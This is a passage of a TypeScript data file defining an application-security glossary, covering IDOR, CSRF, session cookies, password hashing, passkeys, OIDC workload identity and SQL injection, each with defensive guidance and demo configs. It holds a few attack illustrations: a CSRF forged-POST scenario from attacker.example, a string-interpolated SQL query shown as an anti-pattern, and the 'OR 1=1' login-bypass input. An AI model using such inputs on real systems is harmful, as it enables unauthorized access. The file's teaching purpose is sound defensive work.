import type { LexiconTerm } from '../types';

/** Security, AppSec & AI Security terms. Order matches this domain's rows in catalog.ts. */
export const SECURITY_APPSEC_TERMS: LexiconTerm[] = [
  {
    slug: "idor-bola-object-level-authz",
    term: "IDOR & broken object level authorization (BOLA)",
    aka: ["IDOR", "BOLA", "broken object level authorization", "horizontal privilege escalation"],
    domain: "security-appsec",
    short: "Verify the caller owns or is authorized for every object ID on every read, write, and delete.",
    definition: "Broken Object Level Authorization (BOLA), historically called Insecure Direct Object Reference (IDOR), occurs when an API accepts a client-supplied identifier such as an invoice, document, or order ID without checking whether the authenticated principal may access that specific record. Authentication alone only proves who the caller is, not which tenant or user records belong to them. Defense requires deriving the tenant and principal from the verified session on the server and scoping every database lookup and mutation by that ownership predicate rather than trusting client-supplied IDs or hidden fields.",
    voiceLineage: {
      primaryVoice: "OWASP · API Security Top 10",
      voiceId: "owasp-security-engineering",
      traditionNote: "Rooted in the OWASP API Security Top 10 where object-level authorization remains the top failure mode because endpoints check authentication once and forget per-object ownership."
    },
    typicalValues: [
      "Return 404 Not Found (or uniform 403) when a caller requests an object outside their tenant to prevent existence probing.",
      "Scope every ORM query via a mandatory tenant_id / owner_id predicate plus database Row-Level Security as a second layer.",
      "Use unpredictable 128-bit UUIDv4 or ULIDs as defense in depth, never as a substitute for server-side ownership checks."
    ],
    implementationNotes: [
      "Bind the acting principal and tenant_id exclusively from verified server-side session or token claims, never from request bodies or query parameters.",
      "Centralize object authorization inside a repository or policy helper called on every GET, PATCH, PUT, DELETE, and nested sub-resource route.",
      "Verify parent-child ownership chains on nested routes such as /orgs/{orgId}/invoices/{invoiceId} so a caller cannot mix their orgId with another org's invoiceId.",
      "Add automated cross-tenant negative integration tests that replay User A's resource IDs using User B's session token across every endpoint."
    ],
    antiPatterns: [
      "Swapping sequential integers for UUIDs and treating unguessable URLs as access control while leaving queries unscoped.",
      "Checking role membership (e.g., is_member) without verifying that the specific object belongs to the caller's workspace or account.",
      "Enforcing ownership on GET detail pages while forgetting PATCH, DELETE, export, or webhook callback endpoints.",
      "Reading user_id or tenant_id from a hidden form field or JSON payload instead of the authenticated session context."
    ],
    triggerPhrases: [
      "user can see another user's invoice by changing the id",
      "idor vulnerability in api endpoint",
      "bola broken object level authorization",
      "changing order id in url exposes other customer data",
      "horizontal privilege escalation across accounts",
      "missing ownership check on patch or delete"
    ],
    companionTerms: ["multi-tenant-row-level-security", "rbac-abac-rebac-authorization"],
    relatedTerms: ["session-fixation-cookie-flags", "rag-acl-document-level-authz", "jwt-validation-revocation-pitfalls", "least-privilege-data-access", "bopla-mass-assignment"],
    promptRule: "Derive principal and tenant exclusively from verified server-side auth context, scope every object query and mutation by ownership, and add cross-tenant negative tests.",
    promptAvoid: "relying on UUID obscurity, role-only checks without object ownership, or trusting client-supplied user_id or tenant_id.",
    demoConfig: {
      archetype: "sql-table-diff",
      caption: "Caller is authenticated as user_id=42 (tenant_a) and requests GET /invoices/9002. Compare an unscoped primary-key lookup against an ownership-scoped query.",
      leftTable: {
        name: "invoices",
        columns: ["invoice_id", "tenant_id", "owner_id", "amount_cents", "status"],
        rows: [
          [9001, "tenant_a", 42, 4900, "paid"],
          [9002, "tenant_b", 88, 125000, "paid"],
          [9003, "tenant_a", 42, 8900, "open"]
        ]
      },
      modes: [
        {
          id: "unscoped-idor",
          label: "Unscoped lookup by ID (BOLA)",
          sqlSnippet: "SELECT invoice_id, tenant_id, owner_id, amount_cents\nFROM invoices\nWHERE invoice_id = $1; -- $1 = 9002 (no tenant/owner check)",
          outputColumns: ["invoice_id", "tenant_id", "owner_id", "amount_cents"],
          outputRows: [[9002, "tenant_b", 88, 125000]],
          status: "error",
          metricReadout: { label: "Cross-tenant leak", value: "1 foreign record exposed", delta: "200 OK to user 42" },
          highlightRows: [0]
        },
        {
          id: "scoped-authz",
          label: "Session-scoped ownership check",
          sqlSnippet: "SELECT invoice_id, tenant_id, owner_id, amount_cents\nFROM invoices\nWHERE invoice_id = $1\n  AND tenant_id = $2\n  AND owner_id = $3; -- bound from verified session",
          outputColumns: ["invoice_id", "tenant_id", "owner_id", "amount_cents"],
          outputRows: [],
          status: "ok",
          metricReadout: { label: "Cross-tenant leak", value: "0 rows (404 Not Found)", delta: "Blocked" }
        }
      ]
    }
  },
  {
    slug: "csrf-samesite-origin-checks",
    term: "Cross-site request forgery (CSRF)",
    aka: ["CSRF", "XSRF", "cross-site request forgery", "SameSite cookie defense", "Fetch Metadata defense"],
    domain: "security-appsec",
    short: "Block cross-site forged mutations with SameSite cookies, Origin/Sec-Fetch-Site checks, and CSRF tokens.",
    definition: "Cross-Site Request Forgery (CSRF) tricks a victim's browser into sending an authenticated state-changing request from a malicious origin because browsers automatically attach session cookies to cross-site requests. Relying solely on CORS does not block simple HTML form posts, and SameSite=Lax still permits top-level GET navigations if an endpoint mutates state on GET. Defense in depth pairs SameSite=Lax or Strict cookies with server-side Origin and Sec-Fetch-Site verification plus unpredictable per-session synchronizer tokens on state-changing routes.",
    voiceLineage: {
      primaryVoice: "OWASP · Web Application Defense",
      voiceId: "owasp-security-engineering",
      traditionNote: "Follows OWASP's layered CSRF prevention model combining browser cookie attributes, Fetch Metadata headers, and cryptographic request tokens."
    },
    typicalValues: [
      "SameSite=Lax for standard web sessions; SameSite=Strict for high-sensitivity admin or banking sessions.",
      "Synchronizer CSRF tokens generated with at least 128 bits of CSPRNG entropy and compared in constant time.",
      "Reject state-changing requests where Sec-Fetch-Site is cross-site or Origin does not match the exact app origin."
    ],
    implementationNotes: [
      "Keep GET, HEAD, and OPTIONS strictly idempotent and side-effect-free so SameSite=Lax top-level navigations cannot mutate state.",
      "Check Sec-Fetch-Site (allowing same-origin and none for direct navigation) and validate Origin or Referer against an exact allowlist before running mutation handlers.",
      "Require an anti-CSRF synchronizer token or custom non-simple header on cookie-authenticated POST, PUT, PATCH, and DELETE endpoints.",
      "Bind double-submit cookies with an HMAC over the session ID when operating statelessly, because plain unsigned double-submit cookies can be overwritten by a compromised subdomain."
    ],
    antiPatterns: [
      "Performing password resets, logouts, or account deletions via GET links that fire on top-level navigation or image prefetches.",
      "Setting SameSite=None without an explicit cross-site embed requirement and without strict per-session CSRF token validation.",
      "Assuming JSON request bodies prevent CSRF while accepting text/plain or missing Content-Type headers that bypass preflight.",
      "Using unsigned double-submit cookies where a sibling subdomain can plant a matching cookie and forge requests."
    ],
    triggerPhrases: [
      "cross-site request forgery protection",
      "forged form post using session cookie",
      "samesite lax vs strict csrf",
      "validate origin and sec-fetch-site headers",
      "do i still need csrf tokens with samesite",
      "cookie authenticated api csrf vulnerability"
    ],
    companionTerms: ["session-fixation-cookie-flags", "cors-preflight-origin-allowlist"],
    relatedTerms: ["clickjacking-frame-ancestors-csp", "security-headers-defense-in-depth", "open-redirect-allowlist-validation", "xss-csp-trusted-types-sanitization"],
    promptRule: "Enforce SameSite=Lax/Strict cookies, keep GET side-effect-free, verify Sec-Fetch-Site and Origin on mutations, and require per-session CSRF tokens on cookie-auth forms.",
    promptAvoid: "state-changing GET routes, SameSite=None by default, or trusting Content-Type without server verification.",
    demoConfig: {
      archetype: "dag-pipeline-flow",
      caption: "Victim visits attacker.example while signed in to app.example, triggering a hidden cross-site POST to /account/email.",
      nodes: [
        { id: "evil", label: "attacker.example form POST", layer: "Browser" },
        { id: "cookie", label: "SameSite cookie gate", layer: "Browser" },
        { id: "origin", label: "Sec-Fetch-Site / Origin check", layer: "Edge" },
        { id: "token", label: "CSRF synchronizer token", layer: "App" },
        { id: "mutate", label: "Update account email", layer: "Database" }
      ],
      edges: [
        { from: "evil", to: "cookie" },
        { from: "cookie", to: "origin" },
        { from: "origin", to: "token" },
        { from: "token", to: "mutate" }
      ],
      scenarios: [
        {
          id: "unprotected",
          label: "SameSite=None, no Origin or token check",
          nodeStates: { evil: "healthy", cookie: "degraded", origin: "skipped", token: "skipped", mutate: "failed" },
          summaryMetric: { label: "Account takeover", value: "Succeeded (cookie attached)" },
          explanation: "The browser attaches the victim's session cookie to the hidden cross-site form POST, and the server updates the email without checking request origin."
        },
        {
          id: "layered-csrf",
          label: "SameSite=Lax + Fetch Metadata + CSRF token",
          nodeStates: { evil: "healthy", cookie: "healthy", origin: "healthy", token: "healthy", mutate: "skipped" },
          summaryMetric: { label: "Account takeover", value: "Blocked (403 Forbidden)" },
          explanation: "SameSite=Lax strips the session cookie on the cross-site POST, Sec-Fetch-Site: cross-site fails the edge check, and the missing synchronizer token blocks execution."
        }
      ]
    }
  },
  {
    slug: "session-fixation-cookie-flags",
    term: "Secure session management",
    aka: ["session fixation", "HttpOnly Secure cookies", "__Host- cookie prefix", "session rotation"],
    domain: "security-appsec",
    short: "Rotate session IDs on login or privilege change and lock cookies with __Host-, HttpOnly, Secure, and SameSite.",
    definition: "Session fixation occurs when an attacker supplies or pre-seeds a known session identifier before login and the server reuses that same identifier after authentication, handing the attacker an authenticated session. Even when IDs are fresh, cookies lacking HttpOnly, Secure, SameSite, and strict domain/path scoping can be stolen by XSS, downgraded over HTTP, or overwritten by sibling subdomains. Hardened session management regenerates a 128-bit random session ID on every authentication or privilege transition, binds it with the __Host- cookie prefix, and enforces both idle and absolute timeouts.",
    voiceLineage: {
      primaryVoice: "OWASP · Session Management",
      voiceId: "owasp-security-engineering",
      traditionNote: "Draws from the OWASP Session Management Cheat Sheet treating session identifiers as high-value bearer secrets with strict lifecycle and transport controls."
    },
    typicalValues: [
      "At least 128 bits of CSPRNG entropy per opaque session token; store only its SHA-256 hash in the session store.",
      "Idle timeout of 15–60 minutes for sensitive apps and an absolute max lifetime of 8–24 hours (or bounded sliding window).",
      "Cookie attributes: __Host-sid=...; Path=/; Secure; HttpOnly; SameSite=Lax (no Domain attribute)."
    ],
    implementationNotes: [
      "Destroy the pre-login session and mint a brand-new session ID immediately after credential verification, MFA completion, or role elevation.",
      "Use the __Host- cookie prefix (requires Secure, Path=/, and omitted Domain) so sibling subdomains cannot perform cookie-tossing fixation.",
      "Store session state server-side (Redis or Postgres) keyed by a SHA-256 digest of the opaque token so a read-only database leak cannot replay active sessions.",
      "Invalidate active sessions server-side on logout, password reset, MFA change, or account suspension rather than merely clearing the client cookie."
    ],
    antiPatterns: [
      "Accepting session identifiers from URL query strings (e.g., ?JSESSIONID=...), which leak via Referer headers, browser history, and proxy logs.",
      "Keeping the anonymous guest session ID after the user logs in instead of regenerating it.",
      "Setting Domain=.example.com on auth cookies, allowing any compromised marketing or staging subdomain to read or overwrite sessions.",
      "Storing session tokens in localStorage where any XSS payload or third-party script can exfiltrate them directly."
    ],
    triggerPhrases: [
      "regenerate session id after login",
      "session fixation vulnerability",
      "secure httponly samesite cookie flags",
      "cookie tossing from subdomain",
      "store session token in localstorage vs cookie",
      "logout does not invalidate session on server"
    ],
    companionTerms: ["csrf-samesite-origin-checks", "idor-bola-object-level-authz"],
    relatedTerms: ["passkeys-webauthn-phishing-resistance", "tls-certificate-pinning-hsts", "jwt-validation-revocation-pitfalls", "oauth2-pkce-token-rotation", "multi-factor-authentication"],
    promptRule: "Mint a fresh >=128-bit session ID on every login and privilege change, set __Host- cookies with HttpOnly/Secure/SameSite, and revoke server-side on logout.",
    promptAvoid: "reusing pre-auth session IDs, session tokens in URLs or localStorage, and wildcard Domain attributes.",
    demoConfig: {
      archetype: "schema-contract-validator",
      caption: "Session cookie and lifecycle contract evaluated across common misconfigurations that enable session hijacking or fixation.",
      baselineSchema: [
        { field: "name", type: "string", required: true, constraint: "__Host- prefix, no Domain attribute" },
        { field: "HttpOnly", type: "boolean", required: true, constraint: "true (inaccessible to document.cookie)" },
        { field: "Secure", type: "boolean", required: true, constraint: "true (HTTPS transport only)" },
        { field: "SameSite", type: "enum", required: true, constraint: "Lax or Strict" },
        { field: "rotateOnAuth", type: "boolean", required: true, constraint: "new 128-bit ID on login & privilege change" }
      ],
      mutations: [
        {
          id: "hardened-host-cookie",
          label: "__Host-sid + HttpOnly + Secure + SameSite=Lax + rotation",
          diffSummary: "Matches full hardened session contract",
          severity: "compatible",
          failingChecks: [],
          downstreamImpact: "Blocks JS cookie theft, plaintext interception, subdomain cookie tossing, and pre-auth fixation."
        },
        {
          id: "no-rotation",
          label: "Reuse pre-login anonymous session ID after login",
          diffSummary: "~ rotateOnAuth: false",
          severity: "breaking",
          failingChecks: ["pre-authenticated session token persists post-login", "attacker who fixed cookie pre-login gains authenticated access"],
          downstreamImpact: "Enables session fixation whenever an attacker can plant a cookie on a shared device or sibling subdomain."
        },
        {
          id: "missing-httponly-domain",
          label: "Drop HttpOnly and widen Domain=.example.com",
          diffSummary: "~ HttpOnly: false, Domain=.example.com (loses __Host-)",
          severity: "breaking",
          failingChecks: ["document.cookie exposes session to XSS", "compromised blog.example.com can read or overwrite session"],
          downstreamImpact: "Turns any script injection or third-party subdomain compromise into instant session hijacking."
        },
        {
          id: "no-absolute-ttl",
          label: "Sliding timeout only with no absolute session cap",
          diffSummary: "~ absoluteMaxAge: omitted",
          severity: "warning",
          failingChecks: ["stolen cookie can be kept alive indefinitely by periodic pings"],
          downstreamImpact: "Extends attacker persistence window until manual revocation or password change."
        }
      ]
    }
  },
  {
    slug: "password-hashing-argon2-salting",
    term: "Password hashing: Argon2id, salting & peppers",
    aka: ["Argon2id", "password salting", "memory-hard KDF", "password peppering"],
    domain: "security-appsec",
    short: "Hash passwords with memory-hard Argon2id and a unique random salt per user; never use fast hashes.",
    definition: "Passwords have far lower entropy than cryptographic keys, so storing them with fast general-purpose hashes like SHA-256 lets offline attackers crack billions of guesses per second on consumer GPUs after a database leak. Password hashing therefore uses a memory-hard key derivation function — primarily Argon2id, or scrypt/bcrypt when constrained — paired with a unique 128-bit random salt per password to defeat rainbow tables and identical-password detection. Adding an application-side secret pepper stored in a KMS or HSM protects hashes even when only the database dump is exposed.",
    voiceLineage: {
      primaryVoice: "Filippo Valsorda · Applied Cryptography",
      voiceId: "owasp-security-engineering",
      traditionNote: "Reflects modern applied cryptography guidance favoring memory-hard Argon2id with explicit cost parameters and clean upgrade paths over legacy fast hashes."
    },
    typicalValues: [
      "OWASP Argon2id baseline: 19 MiB memory, 2 iterations, 1 parallelism (or 46 MiB / 1 iter) tuned to ~100–300 ms on auth hardware.",
      "Unique 16-byte (128-bit) CSPRNG salt per password stored inside the PHC string format alongside algorithm parameters.",
      "bcrypt fallback: cost factor 10–12 (watch its 72-byte input truncation limit)."
    ],
    implementationNotes: [
      "Store password hashes in the self-describing PHC format ($argon2id$v=19$m=19456,t=2,p=1$...) so cost parameters can be raised transparently on next login.",
      "Run Argon2id verification on a bounded worker pool or dedicated auth queue so concurrent login floods cannot exhaust API memory.",
      "If migrating legacy bcrypt or SHA-256 hashes, wrap existing digests with Argon2id offline immediately and rehash raw passwords on each successful login.",
      "Pair hashing with breached-password checks (k-anonymity prefix queries against Have I Been Pwned) and per-account rate limiting."
    ],
    antiPatterns: [
      "Hashing passwords with MD5, SHA-1, or bare/salted SHA-256, which GPUs crack at tens of billions of guesses per second.",
      "Reusing a single static application-wide salt across all users, exposing identical passwords and enabling bulk cracking.",
      "Silently truncating long passphrases at 72 bytes with bcrypt without pre-hashing or rejecting, causing different passwords to match.",
      "Logging raw plaintext passwords in auth error traces, APM request dumps, or failed validation payloads."
    ],
    triggerPhrases: [
      "how to hash user passwords securely",
      "argon2id vs bcrypt vs scrypt parameters",
      "is salted sha256 safe for passwords",
      "migrate legacy md5 password hashes",
      "password salt vs pepper difference",
      "offline gpu password cracking defense"
    ],
    companionTerms: ["passkeys-webauthn-phishing-resistance", "constant-time-comparison-timing-attacks"],
    relatedTerms: ["envelope-encryption-kms-key-rotation", "secret-scanning-pre-commit-vaulting", "session-fixation-cookie-flags", "authenticated-encryption-aead-gcm"],
    promptRule: "Hash passwords with Argon2id using a unique 128-bit salt per user in PHC format, bound verification concurrency, and support transparent rehashing on login.",
    promptAvoid: "MD5, SHA-1, SHA-256 for passwords, shared salts, or plaintext password logging.",
    demoConfig: {
      archetype: "architecture-tradeoff-dial",
      caption: "Compare password storage schemes across offline GPU/ASIC resistance, memory-hard tunability, dump-only safety, and server latency budget.",
      axes: ["GPU/ASIC Resistance", "Memory-Hard Tuning", "DB-Dump Safety", "Login Latency Budget"],
      options: [
        {
          id: "salted-sha256",
          label: "Salted SHA-256 (fast hash)",
          scores: [10, 5, 15, 98],
          bestFor: "Never for human passwords — suitable only for high-entropy >=128-bit API tokens.",
          avoidWhen: "Storing any user-chosen password or passphrase."
        },
        {
          id: "bcrypt-12",
          label: "bcrypt (cost 12)",
          scores: [68, 40, 72, 65],
          bestFor: "Legacy runtimes or compliance baselines lacking native Argon2id support.",
          avoidWhen: "Building new systems or supporting passphrases longer than 72 bytes."
        },
        {
          id: "argon2id-base",
          label: "Argon2id (per-user salt)",
          scores: [92, 95, 86, 62],
          bestFor: "Default choice for modern web apps balancing GPU resistance and operational simplicity.",
          avoidWhen: "High-risk credential stores that also require external KMS-bound secret protection."
        },
        {
          id: "argon2id-pepper",
          label: "Argon2id + KMS Pepper",
          scores: [95, 95, 98, 48],
          bestFor: "High-value identity stores where a SQL-injection DB dump alone must remain uncrackable.",
          avoidWhen: "Ultra-low-latency edge auth nodes that cannot afford a KMS/HSM round trip or secret management."
        }
      ],
      presets: [
        {
          id: "modern-default",
          label: "Modern web app default",
          recommendedOptionId: "argon2id-base",
          rationale: "Argon2id delivers memory-hard GPU resistance and flexible tuning without adding KMS operational coupling on every login."
        },
        {
          id: "high-assurance",
          label: "High-assurance identity store",
          recommendedOptionId: "argon2id-pepper",
          rationale: "Adding a KMS-managed pepper prevents offline cracking entirely if only the database backup leaks."
        },
        {
          id: "high-entropy-tokens",
          label: "API key / session hash (not passwords)",
          recommendedOptionId: "salted-sha256",
          rationale: "For 128-bit+ random bearer tokens where brute force is infeasible, a fast SHA-256 lookup preserves sub-millisecond latency."
        }
      ]
    }
  },
  {
    slug: "passkeys-webauthn-phishing-resistance",
    term: "Passkeys",
    aka: ["WebAuthn", "FIDO2", "origin-bound credentials", "phishing-resistant MFA"],
    domain: "security-appsec",
    short: "Origin-bound public-key login where the browser verifies the RP domain, defeating AiTM phishing.",
    definition: "WebAuthn and passkeys replace shared secrets with asymmetric key pairs held in a platform authenticator or security key, signing a single-use server challenge bound cryptographically to the relying party's exact origin (rpId). Because the browser or OS supplies the true origin directly to the authenticator, an adversary-in-the-middle (AiTM) reverse proxy at a lookalike domain receives no valid signature, neutralizing real-time phishing that trivially defeats SMS and TOTP codes. Production deployments must verify challenge freshness, rpIdHash, user-verification flags, and signCount while designing phishing-resistant account recovery so fallback flows do not become the weak link.",
    voiceLineage: {
      primaryVoice: "Troy Hunt · Authentication & Breach Defense",
      voiceId: "owasp-security-engineering",
      traditionNote: "Builds on practical breach-defense engineering showing that credential stuffing and real-time phishing proxies persist until authentication is origin-bound and non-replayable."
    },
    typicalValues: [
      "Single-use 32-byte CSPRNG challenge stored server-side with a 2–5 minute TTL and deleted immediately on first verification.",
      "Require userVerification: 'required' for passwordless sign-in or high-risk step-up operations.",
      "Support at least two registered credentials per account (e.g., synced passkey + backup hardware key) to reduce recovery lockouts."
    ],
    implementationNotes: [
      "Verify clientDataJSON.type, exact origin, single-use challenge match, authenticatorData.rpIdHash, UP/UV flags, and signature against the stored public key on the server.",
      "Never trust client-supplied user IDs during assertion; resolve the user strictly from the stored credentialId lookup and verify signCount monotonicity when non-zero.",
      "Harden account recovery (e.g., backup passkey, hardware key, or verified out-of-band identity check) so an attacker cannot bypass passkeys via a weak email-link reset.",
      "Use conditional UI (autocomplete='webauthn') alongside progressive enrollment prompts so users adopt passkeys without breaking existing logins."
    ],
    antiPatterns: [
      "Reusing static challenges or failing to expire challenges after a single verification attempt, allowing signature replay.",
      "Shipping passkeys while leaving SMS OTP or weak security questions enabled as an unrestricted password-reset fallback.",
      "Checking only signature validity while skipping origin, rpIdHash, or user-verification (UV) flag verification.",
      "Blocking all synced passkeys in consumer apps when enterprise hardware-attestation rules are not actually required."
    ],
    triggerPhrases: [
      "prevent aitm phishing proxy stealing mfa",
      "implement passkeys with webauthn",
      "phishing resistant authentication fido2",
      "sms and totp codes phished by evilginx",
      "verify webauthn rpid and challenge on server",
      "passkey account recovery weak link"
    ],
    companionTerms: ["password-hashing-argon2-salting", "session-fixation-cookie-flags"],
    relatedTerms: ["oauth2-pkce-token-rotation", "tls-certificate-pinning-hsts", "service-account-oidc-workload-identity", "zero-trust-least-privilege", "multi-factor-authentication"],
    promptRule: "Implement WebAuthn/passkeys with single-use server challenges, strict origin/rpIdHash/UV verification, and phishing-resistant recovery paths.",
    promptAvoid: "reused challenges, skipping rpId/UV checks, or leaving weak SMS/email fallback resets that bypass passkey security.",
    demoConfig: {
      archetype: "architecture-tradeoff-dial",
      caption: "Compare authentication factors against real-time AiTM phishing resistance, recovery UX, legacy device compatibility, and enterprise hardware attestation.",
      axes: ["AiTM Phishing Defense", "Recovery UX", "Legacy Client Reach", "Hardware Attestation"],
      options: [
        {
          id: "pw-totp",
          label: "Password + TOTP App",
          scores: [25, 82, 98, 10],
          bestFor: "Broad legacy compatibility where devices or browsers cannot support WebAuthn.",
          avoidWhen: "Defending against real-time reverse-proxy phishing (AiTM)."
        },
        {
          id: "synced-passkey",
          label: "Synced Passkey (WebAuthn)",
          scores: [95, 92, 74, 30],
          bestFor: "Consumer and SaaS products wanting phishing-resistant login with low lockout rates.",
          avoidWhen: "Regulated admin access requiring non-exportable FIPS hardware keys."
        },
        {
          id: "hardware-fido2",
          label: "Hardware FIDO2 Security Key",
          scores: [99, 45, 60, 98],
          bestFor: "Production cloud admins, CI/CD approvers, and high-privilege workforce accounts.",
          avoidWhen: "Mass-market consumer onboarding where users do not own security keys."
        }
      ],
      presets: [
        {
          id: "consumer-saas",
          label: "Consumer & B2B SaaS login",
          recommendedOptionId: "synced-passkey",
          rationale: "Synced passkeys stop AiTM phishing while keeping cross-device sign-in and account recovery friction low."
        },
        {
          id: "privileged-workforce",
          label: "Cloud & production admin access",
          recommendedOptionId: "hardware-fido2",
          rationale: "Device-bound FIDO2 keys add non-exportable hardware attestation for privileged operators."
        },
        {
          id: "legacy-fallback",
          label: "Unsupported legacy device fallback",
          recommendedOptionId: "pw-totp",
          rationale: "TOTP works across older clients without WebAuthn, though it does not stop real-time phishing proxies."
        }
      ]
    }
  },
  {
    slug: "service-account-oidc-workload-identity",
    term: "Workload identity federation",
    aka: ["short-lived credentials", "keyless authentication", "keyless cloud auth", "OIDC CI/CD auth", "OIDC role assumption", "short-lived STS tokens", "secret rotation"],
    domain: "security-appsec",
    short: "Exchange platform-issued OIDC tokens for short-lived, scoped cloud credentials instead of storing static keys.",
    definition: "Static cloud keys, service-account JSON files and embedded passwords get copied into repositories, CI variables and laptops, are rarely rotated, and cannot be scoped to a single run. Workload identity federation replaces static cloud keys: a platform such as GitHub Actions, Kubernetes or SPIFFE issues a signed, short-lived OIDC JWT, and the cloud's STS exchanges it for temporary credentials tied to one role. The trust policy checks exact claims (repository, branch, environment, or Kubernetes namespace and service account), so a forked PR or unrelated pod cannot assume the role. Credentials expire on their own without manual rotation, and access can be audited per workload.",
    voiceLineage: {
      primaryVoice: "OWASP · Cloud & IAM Hardening",
      voiceId: "owasp-security-engineering",
      traditionNote: "Aligns with cloud-native OWASP and zero-trust IAM guidance replacing static machine credentials with cryptographically attested short-lived identities."
    },
    typicalValues: ["Sessions of 15–60 minutes for CI deploy jobs, pipelines and other workloads", "Exact `sub` claim pin: `repo:org/app:environment:production`, never `repo:org/*`", "One least-privilege role per pipeline or workload", "Zero static keys in repositories, CI variables or orchestrator connections; remaining secrets in a vault with rotation"],
    implementationNotes: ["Pin both `aud` and `sub` (exact repo, ref, environment, or Kubernetes namespace and service account) in the cloud IAM trust policy.", "Scope each role to the specific buckets, datasets and actions its workload needs. Keep read-only PR preview/plan roles separate from production deploy roles.", "Replace static keys in CI and orchestrator connections with role assumption, delete the old keys, then disable key creation by cloud org policy.", "Keep unavoidable third-party tokens and passwords in a vault with automated rotation, referenced by path. Run secret scanning in CI to block committed keys.", "Audit every STS exchange (e.g., `AssumeRoleWithWebIdentity` in CloudTrail) with the originating `sub` claim."],
    antiPatterns: ["Keeping long-lived AWS keys, service-account JSON or never-rotated database passwords in repos, GitHub secrets, `.env` files or orchestrator connections.", "Writing a wildcard trust policy like `repo:my-org/*:*`, which lets any feature branch or test repo assume prod admin.", "Sharing one admin account or CI role across pipelines, engineers, or staging and production.", "Allowing untrusted fork pull requests (`pull_request_target`) to request OIDC tokens.", "Raising the maximum session to 12 hours to avoid re-authenticating."],
    triggerPhrases: ["replace static aws keys in github actions", "service account key in config", "remove hardcoded secrets", "rotate pipeline credentials", "oidc from ci to the cloud", "kubernetes service account iam role without keys", "wildcard sub claim in oidc trust policy", "least privilege for etl"],
    companionTerms: ["secret-scanning-pre-commit-vaulting", "egress-firewall-metadata-imds-v2"],
    relatedTerms: ["secret-rotation-short-lived-credentials", "mtls-service-mesh-identity", "zero-trust-least-privilege", "ai-data-access-governance"],
    promptRule: "Authenticate CI, pods and pipelines through OIDC federation with exact sub/aud trust policies, short-lived tokens and one least-privilege role per workload. Vault and rotate any remaining secrets.",
    promptAvoid: "static cloud keys in repos or CI, wildcard OIDC subjects, or shared admin and cross-environment roles",
    demoConfig: {
      archetype: "dag-pipeline-flow",
      caption: "CI deploy pipeline authenticating to cloud storage and production clusters: static key stored in CI vs. OIDC workload identity federation.",
      nodes: [
        { id: "ci", label: "CI workflow (main / prod env)", layer: "Runner" },
        { id: "idp", label: "Platform OIDC issuer", layer: "Identity" },
        { id: "sts", label: "Cloud STS (sub + aud check)", layer: "IAM" },
        { id: "creds", label: "15-min scoped STS token", layer: "Runtime" },
        { id: "deploy", label: "Production deploy API", layer: "Cloud" }
      ],
      edges: [
        { from: "ci", to: "idp" },
        { from: "idp", to: "sts" },
        { from: "sts", to: "creds" },
        { from: "creds", to: "deploy" }
      ],
      scenarios: [
        {
          id: "static-key",
          label: "Static IAM key in CI secrets (leaked in log)",
          nodeStates: { ci: "degraded", idp: "skipped", sts: "skipped", creds: "failed", deploy: "failed" },
          summaryMetric: { label: "Exposed credential lifetime", value: "Indefinite until manual revoke" },
          explanation: "A static key printed by a debug step or exfiltrated by a dependency grants permanent access from any IP until someone notices and rotates it."
        },
        {
          id: "oidc-strict",
          label: "OIDC federation with exact env:production sub",
          nodeStates: { ci: "healthy", idp: "healthy", sts: "healthy", creds: "healthy", deploy: "healthy" },
          summaryMetric: { label: "Exposed credential lifetime", value: "15 min (zero stored secrets)" },
          explanation: "STS verifies the signed OIDC JWT matches repo:org/app:environment:production and mints a 15-minute least-privilege token."
        },
        {
          id: "fork-pr-blocked",
          label: "Forked PR attempts to assume prod role",
          nodeStates: { ci: "degraded", idp: "healthy", sts: "failed", creds: "skipped", deploy: "skipped" },
          summaryMetric: { label: "STS decision", value: "AccessDenied (sub mismatch)" },
          explanation: "Because the trust policy pins environment:production, the PR's sub claim is rejected at STS before any credential is minted."
        }
      ]
    }
  },
  {
    slug: "parameterized-queries-sql-injection",
    term: "SQL injection",
    aka: ["SQLi", "prepared statements", "bind parameters"],
    domain: "security-appsec",
    short: "Send SQL structure and untrusted values separately via bind parameters; allowlist dynamic identifiers.",
    definition: "SQL injection happens when untrusted input is concatenated or interpolated into a SQL string, letting user data alter the query's syntax tree to bypass login checks, dump tables, or modify records. Parameterized queries (prepared statements) transmit the SQL template and bound parameter values separately so the database engine treats input strictly as literal data regardless of quotes or keywords. Because bind parameters cannot substitute table names, column names, or sort directions, any dynamic SQL identifier must be mapped through a strict server-side allowlist.",
    voiceLineage: {
      primaryVoice: "Troy Hunt · Web Injection Defense",
      voiceId: "owasp-security-engineering",
      traditionNote: "Grounded in Troy Hunt's and OWASP's long-standing web defense principle that separating code from data at the query driver boundary eliminates SQLi completely."
    },
    typicalValues: [
      "100% of data predicates bound via driver placeholders ($1, ?, :param) — zero string interpolation in WHERE/VALUES clauses.",
      "Explicit enum-to-identifier lookup map for dynamic ORDER BY columns and ASC/DESC direction.",
      "Least-privilege database role without SUPERUSER, FILE, or DDL privileges for application request pools."
    ],
    implementationNotes: [
      "Use parameterized queries or ORM query builders with typed bindings everywhere; audit every raw SQL escape hatch ($queryRawUnsafe, text(), raw()) in CI.",
      "Never try to sanitize SQL with regex blocklists or manual quote escaping, which break on encoding mismatches, numeric contexts, and second-order SQLi.",
      "Validate dynamic table, column, or sort inputs against a fixed compile-time dictionary and inject only the trusted dictionary value.",
      "Handle LIKE wildcards (% and _) explicitly when searching user text so crafted patterns cannot cause full-table regex/wildcard DoS."
    ],
    antiPatterns: [
      "Building queries with template literals (`SELECT * FROM users WHERE email = '${email}'`), even inside an ORM's raw query method.",
      "Interpolating user-controlled sort parameters directly into ORDER BY ${req.query.sort}.",
      "Relying on a WAF or input regex filter to block 'OR 1=1' instead of parameterizing queries.",
      "Interpolating values inside stored procedures using EXEC() or EXECUTE format() without quote_ident/USING bindings."
    ],
    triggerPhrases: [
      "prevent sql injection in node or python",
      "parameterized queries vs escaping strings",
      "dynamic order by column sql injection",
      "raw sql template string vulnerability",
      "login bypassed with or 1=1 payload",
      "second order sql injection"
    ],
    companionTerms: ["command-injection-argv-isolation", "idor-bola-object-level-authz"],
    relatedTerms: ["llm-output-sink-sanitization", "path-traversal-canonical-root", "multi-tenant-row-level-security", "least-privilege-data-access"],
    promptRule: "Bind every SQL value with parameterized placeholders, map dynamic identifiers through a strict server-side allowlist, and ban raw string interpolation in queries.",
    promptAvoid: "SQL template-string interpolation, regex/WAF-only SQLi filtering, and unvalidated ORDER BY columns.",
    demoConfig: {
      archetype: "sql-table-diff",
